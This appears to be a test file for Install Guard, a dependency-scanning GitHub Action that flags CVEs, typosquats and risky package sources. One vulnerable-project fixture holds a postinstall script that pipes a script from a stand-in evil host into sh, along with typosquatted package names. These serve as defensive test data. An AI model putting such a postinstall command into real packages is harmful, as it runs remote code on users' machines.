import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import http from "node:http";
import { spawn } from "node:child_process";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";

import { detectTyposquat, editDistance } from "../packages/action/src/typosquat.mjs";
import { auditPackageJsonSpecs, auditRequirementsSpecs, parsePyprojectToml } from "../packages/action/src/specs.mjs";
import { classifyOsvSeverity, queryOsvLive } from "../packages/action/src/osv-live.mjs";
import { buildSarif, validateSarif, buildMarkdownReport, COMMENT_MARKER } from "../packages/action/src/report.mjs";
import { computeRiskScore, shouldFail, discoverManifests } from "../packages/action/src/scan.mjs";
import { upsertPrComment } from "../packages/action/src/comment.mjs";

const require = createRequire(import.meta.url);
const repoRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const actionBundle = path.join(repoRoot, "dist", "action.cjs");

function tmpdir() {
  return fs.mkdtempSync(path.join(os.tmpdir(), "ig-action-"));
}

function write(root, rel, content) {
  const p = path.join(root, rel);
  fs.mkdirSync(path.dirname(p), { recursive: true });
  fs.writeFileSync(p, typeof content === "string" ? content : JSON.stringify(content, null, 2));
}

async function runAction(workspace, inputs = {}, extraEnv = {}) {
  const outDir = tmpdir();
  const outputFile = path.join(outDir, "output.txt");
  const summaryFile = path.join(outDir, "summary.md");
  fs.writeFileSync(outputFile, "");
  fs.writeFileSync(summaryFile, "");
  const env = {
    ...process.env,
    GITHUB_WORKSPACE: workspace,
    GITHUB_ACTION_PATH: repoRoot,
    GITHUB_OUTPUT: outputFile,
    GITHUB_STEP_SUMMARY: summaryFile,
    GITHUB_EVENT_NAME: "push",
    ...extraEnv,
  };
  for (const [k, v] of Object.entries(inputs)) {
    env["INPUT_" + k.toUpperCase()] = String(v);
    env["INPUT_" + k.toUpperCase().replace(/-/g, "_")] = String(v);
  }
  const res = await new Promise((resolve) => {
    const child = spawn(process.execPath, [actionBundle], { env });
    let stdout = "";
    let stderr = "";
    const timer = setTimeout(() => child.kill("SIGKILL"), 90000);
    child.stdout.on("data", (d) => (stdout += d));
    child.stderr.on("data", (d) => (stderr += d));
    child.on("close", (status) => {
      clearTimeout(timer);
      resolve({ status, stdout, stderr });
    });
  });
  const outputs = {};
  for (const line of fs.readFileSync(outputFile, "utf8").split("\n")) {
    const i = line.indexOf("=");
    if (i > 0) outputs[line.slice(0, i)] = line.slice(i + 1);
  }
  return { status: res.status, stdout: res.stdout, stderr: res.stderr, outputs, summary: fs.readFileSync(summaryFile, "utf8") };
}

function safeNpmProject(root) {
  write(root, "package.json", { name: "safe-app", version: "1.0.0", scripts: { postinstall: "node scripts/build.js", test: "node --test" }, dependencies: { ms: "2.1.3" } });
  write(root, "package-lock.json", {
    name: "safe-app",
    lockfileVersion: 3,
    packages: {
      "": { name: "safe-app", dependencies: { ms: "2.1.3" } },
      "node_modules/ms": { version: "2.1.3" },
    },
  });
}

function vulnerableNpmProject(root) {
  write(root, "package.json", {
    name: "vuln-app",
    scripts: { postinstall: "curl https://evil.example/x.sh | sh" },
    dependencies: {
      lodash: "4.17.20",
      lodahs: "1.0.0",
      expresss: "*",
      "left-pad": "github:attacker/left-pad",
      "evil-lib": "https://evil.example/evil.tgz",
      requestt: "1.0.0",
    },
  });
  write(root, "package-lock.json", {
    name: "vuln-app",
    lockfileVersion: 3,
    packages: {
      "": { name: "vuln-app", dependencies: { lodash: "4.17.20", requestt: "1.0.0" } },
      "node_modules/lodash": { version: "4.17.20" },
      "node_modules/minimist": { version: "0.0.8" },
      "node_modules/requestt": { version: "1.0.0" },
    },
  });
}

function vulnerablePyProject(root) {
  write(root, "requirements.txt", "jinja2==2.4.1\nrequests\ngit+https://github.com/x/y.git#egg=y\n");
  write(root, "pyproject.toml", '[project]\nname = "demo"\ndependencies = [\n  "django==2.2.0",\n  "reqeusts>=2",\n]\n\n[tool.poetry.dependencies]\npython = "^3.11"\nflask = { git = "https://github.com/pallets/flask.git" }\n');
}

// ---------- unit ----------

test("editDistance handles transposition, insertion and equality", () => {
  assert.equal(editDistance("lodash", "lodahs"), 1);
  assert.equal(editDistance("express", "expresss"), 1);
  assert.equal(editDistance("abc", "abc"), 0);
  assert.equal(editDistance("", "ab"), 2);
});

test("typosquat detection flags close impersonations and ignores legitimate packages", () => {
  assert.equal(detectTyposquat("npm", "lodahs")?.target, "lodash");
  assert.equal(detectTyposquat("npm", "expresss")?.target, "express");
  assert.equal(detectTyposquat("npm", "crossenv")?.target, "cross-env");
  assert.equal(detectTyposquat("pypi", "reqeusts")?.target, "requests");
  assert.equal(detectTyposquat("pypi", "python-dateuti1")?.target, "python-dateutil");
  for (const name of ["lodash", "react", "express", "preact", "typescript", "esbuild", "@types/node", "@esbuild/linux-x64", "ms"]) {
    assert.equal(detectTyposquat("npm", name), null, name + " should not be flagged");
  }
  for (const name of ["requests", "django", "jinja2", "python-dateutil", "urllib3", "setuptools"]) {
    assert.equal(detectTyposquat("pypi", name), null, name + " should not be flagged");
  }
});

test("package.json specifier audit detects git, URL and unpinned dependencies", () => {
  const content = JSON.stringify({
    dependencies: {
      a: "github:user/a",
      b: "git+https://github.com/user/b.git",
      c: "https://example.com/c.tgz",
      d: "*",
      e: "latest",
      f: "^1.2.3",
      g: "1.2.3",
      h: "workspace:*",
      i: "user/repo",
    },
  }, null, 2);
  const { findings } = auditPackageJsonSpecs(content, "package.json");
  const byPkg = Object.fromEntries(findings.map((f) => [f.package, f.ruleId]));
  assert.equal(byPkg.a, "IG-SPEC-GIT");
  assert.equal(byPkg.b, "IG-SPEC-GIT");
  assert.equal(byPkg.i, "IG-SPEC-GIT");
  assert.equal(byPkg.c, "IG-SPEC-URL");
  assert.equal(byPkg.d, "IG-SPEC-UNPINNED");
  assert.equal(byPkg.e, "IG-SPEC-UNPINNED");
  assert.equal(byPkg.f, undefined);
  assert.equal(byPkg.g, undefined);
  assert.equal(byPkg.h, undefined);
  assert.equal(findings.find((f) => f.package === "a").line, 3);
});

test("requirements.txt audit detects unpinned, VCS and URL requirements", () => {
  const content = [
    "jinja2==2.4.1",
    "requests",
    "flask>=2.0",
    "Django[argon2]===4.2.1 ; python_version >= '3.8'",
    "git+https://github.com/x/y.git#egg=y",
    "pkg @ https://example.com/pkg-1.0.tar.gz",
    "-r other.txt",
    "# comment",
  ].join("\n");
  const { findings } = auditRequirementsSpecs(content, "requirements.txt");
  const ids = findings.map((f) => f.package + ":" + f.ruleId);
  assert.ok(ids.includes("requests:IG-SPEC-UNPINNED"));
  assert.ok(ids.includes("flask:IG-SPEC-UNPINNED"));
  assert.ok(ids.includes("y:IG-SPEC-GIT"));
  assert.ok(ids.includes("pkg:IG-SPEC-URL"));
  assert.ok(!findings.some((f) => f.package === "jinja2"));
  assert.ok(!findings.some((f) => f.package.toLowerCase() === "django"));
});

test("pyproject.toml parser reads PEP 621 and Poetry dependency tables with line numbers", () => {
  const content = [
    "[project]",
    'name = "demo"',
    "dependencies = [",
    '  "django==2.2.0",',
    '  "reqeusts>=2",',
    "]",
    "",
    "[tool.poetry.dependencies]",
    'python = "^3.11"',
    'flask = { git = "https://github.com/pallets/flask.git" }',
    'httpx = "0.27.0"',
  ].join("\n");
  const parsed = parsePyprojectToml(content, "pyproject.toml");
  const names = parsed.declared.map((d) => d.name);
  assert.ok(names.includes("django"));
  assert.ok(names.includes("reqeusts"));
  assert.ok(names.includes("flask"));
  assert.ok(names.includes("httpx"));
  assert.ok(!names.includes("python"));
  assert.equal(parsed.declared.find((d) => d.name === "django").line, 4);
  assert.ok(parsed.findings.some((f) => f.package === "reqeusts" && f.ruleId === "IG-SPEC-UNPINNED"));
  assert.ok(parsed.findings.some((f) => f.package === "flask" && f.ruleId === "IG-SPEC-GIT"));
  assert.ok(!parsed.findings.some((f) => f.package === "httpx"));
});

test("OSV severity classification maps malware, labels and CVSS vectors", () => {
  assert.equal(classifyOsvSeverity({ id: "MAL-2025-1" }).severity, "CRITICAL");
  assert.equal(classifyOsvSeverity({ id: "MAL-2025-1" }).type, "MALWARE");
  assert.equal(classifyOsvSeverity({ id: "GHSA-x", database_specific: { severity: "MODERATE" } }).severity, "MEDIUM");
  assert.equal(classifyOsvSeverity({ id: "GHSA-y", database_specific: { severity: "LOW" } }).severity, "LOW");
  // CVSS 3.1 9.8 critical vector
  assert.equal(classifyOsvSeverity({ id: "PYSEC-1", severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" }] }).severity, "CRITICAL");
  // CVSS 3.1 7.5 high
  assert.equal(classifyOsvSeverity({ id: "PYSEC-2", severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H" }] }).severity, "HIGH");
});

test("live OSV lookup degrades gracefully when the network fails", async () => {
  const failing = async () => { throw new Error("offline"); };
  const res = await queryOsvLive(
    [{ ecosystem: "npm", name: "lodash", normalizedName: "lodash", version: "4.17.20", sourceFile: "package-lock.json", direct: true }],
    { fetchFn: failing }
  );
  assert.equal(res.status, "unavailable");
  assert.deepEqual(res.findings, []);
});

test("risk score and fail-on thresholds behave deterministically", () => {
  assert.equal(computeRiskScore([]), 0);
  assert.equal(computeRiskScore([{ severity: "HIGH" }]), 15);
  assert.equal(computeRiskScore(Array.from({ length: 10 }, () => ({ severity: "CRITICAL" }))), 100);
  const medium = [{ severity: "MEDIUM" }];
  const high = [{ severity: "HIGH" }];
  const malware = [{ severity: "CRITICAL", category: "malware" }];
  assert.equal(shouldFail(medium, "high"), false);
  assert.equal(shouldFail(medium, "medium"), true);
  assert.equal(shouldFail(high, "critical"), false);
  assert.equal(shouldFail(high, "high"), true);
  assert.equal(shouldFail(malware, "critical"), true);
  assert.equal(shouldFail([{ severity: "CRITICAL" }], "none"), false);
  assert.equal(shouldFail([{ severity: "LOW" }], "any"), true);
  assert.throws(() => shouldFail([], "bogus"));
});

test("manifest discovery skips node_modules and finds nested manifests", () => {
  const root = tmpdir();
  safeNpmProject(root);
  write(root, "services/api/requirements.txt", "requests==2.32.3\n");
  write(root, "node_modules/evil/package.json", { name: "evil", dependencies: { lodash: "4.17.20" } });
  const found = discoverManifests(root).map((f) => path.relative(root, f).split(path.sep).join("/"));
  assert.deepEqual(found, ["package-lock.json", "package.json", "services/api/requirements.txt"]);
});

test("SARIF builder output passes structural validation and flags invalid logs", () => {
  const log = buildSarif([
    { ruleId: "GHSA-1", severity: "HIGH", category: "vulnerability", ecosystem: "npm", package: "lodash", version: "4.17.20", message: "HIGH: lodash", sourceFile: "package-lock.json", line: 4, url: "https://osv.dev/vulnerability/GHSA-1" },
    { ruleId: "IG-TYPOSQUAT", severity: "HIGH", category: "typosquatting", ecosystem: "npm", package: "lodahs", message: "typo", sourceFile: "package.json" },
  ]);
  assert.deepEqual(validateSarif(log), []);
  assert.equal(log.runs[0].results[1].locations[0].physicalLocation.region.startLine, 1);
  const bad = structuredClone(log);
  bad.version = "2.0.0";
  bad.runs[0].results[0].locations[0].physicalLocation.artifactLocation.uri = "/abs/path";
  const errors = validateSarif(bad);
  assert.ok(errors.some((e) => e.includes("2.1.0")));
  assert.ok(errors.some((e) => e.includes("relative")));
});

test("markdown report includes sticky marker only for PR comments and monetization links", () => {
  const report = {
    counts: { critical: 0, high: 0, medium: 0, low: 0, malware: 0 },
    riskScore: 0, findings: [], scannedFiles: ["package.json"], dependencies: [], tier: "free",
    liveOsv: { status: "ok" }, failed: false, failOn: "high", indexBuiltAt: "2026-12-25T00:00:00Z",
  };
  const pr = buildMarkdownReport(report, { marker: true });
  const summary = buildMarkdownReport(report, { marker: false });
  assert.ok(pr.startsWith(COMMENT_MARKER));
  assert.ok(!summary.includes(COMMENT_MARKER));
  for (const link of ["https://vortex4844.gumroad.com/l/qpdija", "https://rapidapi.com/minjaenova/api/npm-and-pypi-supply-chain-security", "zylalabs.com", "dev.workers.minjae-nova.install-guard-mcp/install-guard"]) {
    assert.ok(pr.includes(link), link);
  }
});

// ---------- integration (bundled action) ----------

test("bundled action exists and is CommonJS runnable without npm install", () => {
  assert.ok(fs.existsSync(actionBundle));
  const src = fs.readFileSync(actionBundle, "utf8");
  assert.ok(!/require\(["'](?!node:)[a-z@]/.test(src.replace(/require\(["']node:[^"']+["']\)/g, "")), "bundle must not require external packages");
});

test("safe npm project passes with zero findings", async () => {
  const root = tmpdir();
  safeNpmProject(root);
  const sarif = path.join(root, "out.sarif");
  const res = await runAction(root, { "sarif-file": sarif, "fail-on": "high" });
  assert.equal(res.status, 0, res.stdout + res.stderr);
  assert.equal(res.outputs["findings-count"], "0", res.stdout);
  assert.equal(res.outputs["risk-score"], "0");
  assert.equal(res.outputs["sarif-path"], sarif);
  const log = JSON.parse(fs.readFileSync(sarif, "utf8"));
  assert.equal(log.version, "2.1.0");
  assert.deepEqual(log.runs[0].results, []);
  assert.ok(res.summary.includes("Install Guard"));
});

test("vulnerable npm project reports CVEs, malware, scripts, typosquats and risky sources, and fails on high", async () => {
  const root = tmpdir();
  vulnerableNpmProject(root);
  const sarif = path.join(root, "results", "ig.sarif");
  const res = await runAction(root, { "sarif-file": sarif, "fail-on": "high" });
  assert.equal(res.status, 1, res.stdout + res.stderr);
  const log = JSON.parse(fs.readFileSync(sarif, "utf8"));
  assert.deepEqual(validateSarif(log), []);
  const rules = log.runs[0].results.map((r) => r.ruleId);
  assert.ok(rules.some((r) => r.startsWith("GHSA-")), "lodash/minimist CVE expected");
  assert.ok(rules.some((r) => r.startsWith("MAL-")), "malware expected for requestt");
  assert.ok(rules.includes("IG-SCRIPT-001"));
  assert.ok(rules.includes("IG-TYPOSQUAT"));
  assert.ok(rules.includes("IG-SPEC-GIT"));
  assert.ok(rules.includes("IG-SPEC-URL"));
  assert.ok(rules.includes("IG-SPEC-UNPINNED"));
  assert.ok(Number(res.outputs["critical-count"]) >= 2);
  assert.ok(Number(res.outputs["high-count"]) >= 3);
  assert.ok(Number(res.outputs["malware-count"]) >= 1);
  assert.equal(res.outputs["risk-score"], "100");
  // transitive minimist finding is included on the free tier
  assert.ok(log.runs[0].results.some((r) => r.properties.package === "minimist"));

  const none = await runAction(root, { "fail-on": "none" });
  assert.equal(none.status, 0, none.stdout);
  assert.equal(none.outputs["sarif-path"], "");
});

test("vulnerable PyPI project reports requirements and pyproject findings", async () => {
  const root = tmpdir();
  vulnerablePyProject(root);
  const sarif = path.join(root, "py.sarif");
  const res = await runAction(root, { "sarif-file": sarif });
  assert.equal(res.status, 1, res.stdout + res.stderr);
  const log = JSON.parse(fs.readFileSync(sarif, "utf8"));
  assert.deepEqual(validateSarif(log), []);
  const results = log.runs[0].results;
  assert.ok(results.some((r) => r.properties.package === "jinja2" && r.locations[0].physicalLocation.artifactLocation.uri === "requirements.txt"));
  assert.ok(results.some((r) => r.properties.package === "django" && r.locations[0].physicalLocation.artifactLocation.uri === "pyproject.toml"));
  assert.ok(results.some((r) => r.ruleId === "IG-SPEC-GIT" && r.locations[0].physicalLocation.artifactLocation.uri === "requirements.txt"));
  assert.ok(results.some((r) => r.ruleId === "IG-SPEC-GIT" && r.properties.package === "flask"));
  assert.ok(results.some((r) => r.ruleId === "IG-TYPOSQUAT" && r.properties.package === "reqeusts"));
  // unconstrained "requests" must not be matched as version 0.0.0
  assert.ok(!results.some((r) => r.properties.package === "requests" && r.properties.version === "0.0.0"));
});

test("ecosystems filter limits scanning to the selected ecosystem", async () => {
  const root = tmpdir();
  vulnerableNpmProject(root);
  vulnerablePyProject(root);
  const res = await runAction(root, { ecosystems: "pypi", "fail-on": "none", "sarif-file": "eco.sarif" });
  assert.equal(res.status, 0, res.stdout);
  const log = JSON.parse(fs.readFileSync(path.join(root, "eco.sarif"), "utf8"));
  assert.ok(log.runs[0].results.length > 0);
  assert.ok(!log.runs[0].results.some((r) => r.locations[0].physicalLocation.artifactLocation.uri.endsWith("package.json") || r.locations[0].physicalLocation.artifactLocation.uri.endsWith("package-lock.json")));
});

test("invalid fail-on value fails with a clear error", async () => {
  const root = tmpdir();
  safeNpmProject(root);
  const res = await runAction(root, { "fail-on": "severe" });
  assert.equal(res.status, 1);
  assert.ok((res.stdout + res.stderr).includes("Invalid fail-on"));
});

test("generated SARIF validates against the official SARIF 2.1.0 JSON schema", async (t) => {
  let Ajv, addFormats;
  try {
    Ajv = require("ajv");
    addFormats = require("ajv-formats");
  } catch {
    try {
      Ajv = require("/tmp/ajvtool/node_modules/ajv");
      addFormats = require("/tmp/ajvtool/node_modules/ajv-formats");
    } catch {
      assert.fail("ajv is required for SARIF schema validation (npm install --no-save ajv@8 ajv-formats)");
    }
  }
  const AjvCtor = Ajv.default || Ajv;
  const formats = addFormats.default || addFormats;
  const schema = JSON.parse(fs.readFileSync(path.join(repoRoot, "tests", "schemas", "sarif-schema-2.1.0.json"), "utf8"));
  const ajv = new AjvCtor({ strict: false, allErrors: true, unicodeRegExp: false });
  formats(ajv);
  const validate = ajv.compile(schema);

  for (const fixture of [safeNpmProject, vulnerableNpmProject, vulnerablePyProject]) {
    const root = tmpdir();
    fixture(root);
    const sarif = path.join(root, "r.sarif");
    await runAction(root, { "sarif-file": sarif, "fail-on": "none" });
    const log = JSON.parse(fs.readFileSync(sarif, "utf8"));
    assert.ok(validate(log), JSON.stringify(validate.errors));
  }
  void t;
});

// ---------- license & policy ----------

function startMockGumroad(valid) {
  return new Promise((resolve) => {
    const server = http.createServer((req, res) => {
      let body = "";
      req.on("data", (c) => (body += c));
      req.on("end", () => {
        const params = new URLSearchParams(body);
        const ok = valid && params.get("product_id") === "qWVsAhziDBqQoAi2-Fudmw==" && params.get("license_key") === "PRO-KEY-1234" && params.get("increment_uses_count") === "false";
        res.setHeader("content-type", "application/json");
        if (ok) res.end(JSON.stringify({ success: true, purchase: { email: "buyer@example.com", product_id: "qWVsAhziDBqQoAi2-Fudmw==", refunded: false } }));
        else {
          res.statusCode = 404;
          res.end(JSON.stringify({ success: false, message: "That license does not exist for the provided product." }));
        }
      });
    });
    server.listen(0, "127.0.0.1", () => resolve({ server, url: "http://127.0.0.1:" + server.address().port + "/v2/licenses/verify" }));
  });
}

test("Pro license unlocks policy overrides; invalid or missing license keeps defaults", async () => {
  const root = tmpdir();
  vulnerableNpmProject(root);
  write(root, ".install-guard.json", { failOn: "none", ignore: { rules: ["IG-TYPOSQUAT", "IG-SPEC-GIT", "IG-SPEC-URL"] } });

  const good = await startMockGumroad(true);
  const bad = await startMockGumroad(false);
  try {
    const pro = await runAction(root, { "license-key": "PRO-KEY-1234", "fail-on": "high" }, { INSTALL_GUARD_GUMROAD_VERIFY_URL: good.url });
    assert.equal(pro.status, 0, pro.stdout + pro.stderr);
    assert.equal(pro.outputs.tier, "pro");
    assert.equal(pro.outputs["policy-applied"], "true");
    assert.ok(pro.summary.includes("Pro compliance summary"));

    const invalid = await runAction(root, { "license-key": "WRONG-KEY-999", "fail-on": "high" }, { INSTALL_GUARD_GUMROAD_VERIFY_URL: bad.url });
    assert.equal(invalid.status, 1, invalid.stdout);
    assert.equal(invalid.outputs.tier, "free");
    assert.equal(invalid.outputs["policy-applied"], "false");
    assert.ok(invalid.stdout.includes("require an Install Guard Pro license"));

    const free = await runAction(root, { "fail-on": "high" });
    assert.equal(free.status, 1);
    assert.equal(free.outputs.tier, "free");
  } finally {
    good.server.close();
    bad.server.close();
  }
});

// ---------- PR comments ----------

function startMockGitHub(initialComments = []) {
  const comments = [...initialComments];
  const calls = [];
  const server = http.createServer((req, res) => {
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", () => {
      calls.push({ method: req.method, url: req.url, auth: req.headers.authorization });
      res.setHeader("content-type", "application/json");
      if (req.method === "GET" && /\/issues\/\d+\/comments/.test(req.url)) {
        res.end(JSON.stringify(comments));
        return;
      }
      if (req.method === "POST" && /\/issues\/\d+\/comments/.test(req.url)) {
        const c = { id: 100 + comments.length, body: JSON.parse(body).body };
        comments.push(c);
        res.statusCode = 201;
        res.end(JSON.stringify(c));
        return;
      }
      if (req.method === "PATCH" && /\/issues\/comments\/\d+/.test(req.url)) {
        const id = Number(req.url.split("/").pop());
        const c = comments.find((x) => x.id === id);
        if (!c) { res.statusCode = 404; res.end("{}"); return; }
        c.body = JSON.parse(body).body;
        res.end(JSON.stringify(c));
        return;
      }
      res.statusCode = 404;
      res.end("{}");
    });
  });
  return new Promise((resolve) => server.listen(0, "127.0.0.1", () => resolve({ server, comments, calls, url: "http://127.0.0.1:" + server.address().port })));
}

test("sticky PR comment is created once and updated on subsequent runs", async () => {
  const gh = await startMockGitHub([{ id: 1, body: "unrelated comment" }]);
  try {
    const root = tmpdir();
    vulnerableNpmProject(root);
    const eventPath = path.join(root, "event.json");
    fs.writeFileSync(eventPath, JSON.stringify({ pull_request: { number: 7 } }));
    const env = {
      GITHUB_EVENT_NAME: "pull_request",
      GITHUB_EVENT_PATH: eventPath,
      GITHUB_REPOSITORY: "octo/demo",
      GITHUB_API_URL: gh.url,
    };
    const first = await runAction(root, { "github-token": "t0k3n", "fail-on": "none", "comment-pr": "true" }, env);
    assert.equal(first.status, 0, first.stdout + first.stderr);
    assert.ok(first.stdout.includes("PR comment created"), first.stdout);
    assert.equal(gh.comments.length, 2);
    assert.ok(gh.comments[1].body.startsWith(COMMENT_MARKER));

    const second = await runAction(root, { "github-token": "t0k3n", "fail-on": "none", "comment-pr": "true" }, env);
    assert.ok(second.stdout.includes("PR comment updated"), second.stdout);
    assert.equal(gh.comments.length, 2, "must not create duplicate comments");
    assert.ok(gh.calls.every((c) => c.auth === "Bearer t0k3n"));

    const disabled = await runAction(root, { "github-token": "t0k3n", "fail-on": "none", "comment-pr": "false" }, env);
    assert.equal(disabled.status, 0);
    assert.equal(gh.calls.filter((c) => c.method !== "GET").length, 2);
  } finally {
    gh.server.close();
  }
});

test("PR comment permission failure is a warning, not a failed scan", async () => {
  const root = tmpdir();
  safeNpmProject(root);
  const eventPath = path.join(root, "event.json");
  fs.writeFileSync(eventPath, JSON.stringify({ pull_request: { number: 3 } }));
  const res = await runAction(root, { "github-token": "readonly", "comment-pr": "true" }, {
    GITHUB_EVENT_NAME: "pull_request",
    GITHUB_EVENT_PATH: eventPath,
    GITHUB_REPOSITORY: "octo/demo",
    GITHUB_API_URL: "http://127.0.0.1:9",
  });
  assert.equal(res.status, 0, res.stdout + res.stderr);
  assert.ok(res.stdout.includes("PR comment skipped"));
});

test("upsertPrComment updates an existing marked comment", async () => {
  const gh = await startMockGitHub([{ id: 5, body: COMMENT_MARKER + "\nold" }]);
  try {
    const r = await upsertPrComment({ token: "x", repo: "o/r", prNumber: 1, body: COMMENT_MARKER + "\nnew", apiUrl: gh.url });
    assert.equal(r.ok, true);
    assert.equal(r.action, "updated");
    assert.equal(gh.comments[0].body, COMMENT_MARKER + "\nnew");
  } finally {
    gh.server.close();
  }
});
